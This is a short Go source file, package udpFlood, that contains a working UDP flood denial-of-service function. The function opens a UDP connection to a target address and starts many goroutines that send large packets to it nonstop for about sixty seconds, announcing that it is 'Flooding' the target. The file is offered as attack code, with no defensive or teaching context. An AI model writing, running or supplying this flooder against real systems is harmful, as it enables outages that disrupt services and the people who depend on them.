package udpFlood

import (
	"fmt"
	"net"
	"sync"
	"time"
)

func DOS(fullAddr string, threads int) error {
	buf := make([]byte, 6666)

	// run for 60 seconds
	ticker := time.NewTicker(time.Duration(60) * time.Second)

	//Establish udp
	conn, err := net.Dial("udp", fullAddr)
	if err != nil {
		fmt.Println(err)
	} else {
		fmt.Printf("Flooding %s\n", fullAddr)
		wg := sync.WaitGroup{}
		for i := 0; i < threads; i++ {
			wg.Add(1)
			go func() {
				defer wg.Done()
				for {
					select {
					case <-ticker.C:
						return
					default:
						conn.Write(buf)
					}
				}
			}()
		}
		wg.Wait()
	}

	return nil
}
